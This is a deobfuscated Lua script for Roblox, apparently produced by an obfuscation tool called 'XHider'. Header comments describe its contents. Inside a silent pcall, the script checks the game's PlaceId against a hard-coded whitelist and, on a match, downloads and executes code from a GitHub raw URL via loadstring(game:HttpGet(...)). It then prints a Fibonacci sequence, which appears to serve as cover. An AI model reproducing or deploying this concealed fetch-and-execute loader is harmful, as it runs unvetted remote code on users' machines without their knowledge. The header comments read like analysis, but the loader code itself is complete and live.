-- luaobfuscator_chaotic_good_mode Deobfuscated
-- Static lift: 2 XOR-decoded call sites inlined
-- NOTE: payload contains a PlaceId-gated remote loader:
--   loadstring(game:HttpGet("<github raw url>"))
--   (guarded by a PlaceId whitelist; inert outside Roblox)
--// This file was created by XHider v1.2 [https://discord.gg/hATuHQaQRb]

local v0=string.char local v1=string.byte local v2=string.sub local v4=bit32 or bit local v5=v4.bxor local v6=table.concat local v7=table.insert local function v3(v4,v8)local v9={}for v3=1,#v4,1 do v7(v9,v0(v5(v1(v2(v4,v3,v3+1)),v1(v2(v8,1+v3%#v8,(1+v3%#v8)+1)))%256))end return v6(v9)end local v0=pcall(function()local v0={[2753915549]=true;[85211729168715]=true,[4442272183]=true;[79091703265657]=true,[7449423635]=true,[100117331123089]=true}if v0[game["PlaceId"]]then(loadstring(game:HttpGet("https://github.com/TlDinhKhoi/Util/raw/refs/heads/main/ThongBao/ApiNoEncodeDuyBeo")))()end end)if not v0 then end local v1=0 local v2=1 print(v1)while v2<=10000 do print(v2)local v0=v1+v2 v1=v2 v2=v0 end